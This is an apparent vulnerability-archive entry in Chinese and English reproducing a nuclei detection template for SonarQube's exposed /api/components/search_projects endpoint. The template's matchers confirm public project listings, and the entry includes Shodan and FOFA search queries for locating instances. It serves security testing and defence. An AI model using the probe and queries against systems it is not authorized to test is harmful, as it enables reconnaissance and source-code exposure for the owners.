---
title: 'sonarqube-projects-disclosure: SonarQube - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: sonarsource
product: SonarQube
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sonarqube-projects-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/Ddm9-CeYMbbDdaoi_IAVkild0bxLbFOdPMGM-k0Q0V4xmmSueY-c24l9K4QhdjMnuCSuzO7e_uCxkOlmiK9mJhqIQlZecMbWvU9H0I7o
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sonarqube-projects-disclosure.yaml
---

# sonarqube-projects-disclosure: SonarQube - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ddm9-CeYMbbDdaoi_IAVkild0bxLbFOdPMGM-k0Q0V4xmmSueY-c24l9K4QhdjMnuCSuzO7e_uCxkOlmiK9mJhqIQlZecMbWvU9H0I7o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SonarQube
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Information leakage vulnerability in an interface of SonarQube, you can download the source code through the tool.

## PoC

```yaml
id: sonarqube-projects-disclosure

info:
  name: SonarQube - Information Disclosure
  author: DhiyaneshDk
  severity: medium
  description: |
    Information leakage vulnerability in an interface of SonarQube, you can download the source code through the tool.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/webapp/SonarQube/SonarQube%20search_projects%20%E9%A1%B9%E7%9B%AE%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
    - https://github.com/deletescape/sloot
  classification:
    cpe: cpe:2.3:a:sonarsource:sonarqube:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: sonarsource
    product: sonarqube
    shodan-query: title:"Sonarqube"
    fofa-query: app="sonarQube-代码管理"
  tags: sonarqube,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/components/search_projects"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"visibility":"public"'
          - '{"organization'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100bfd162d6a7858490ab23861538e4d07147075083cfb901c87d6436b2f3bf1372022100824dc9b6ee9ca856928d7cd93d468c7c24a64cd86839d8219655715636692a28:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sonarqube-projects-disclosure-sonarqube-information-disclosure.yaml`](../../pocs/2025/2025_sonarqube-projects-disclosure-sonarqube-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sonarqube-projects-disclosure.yaml
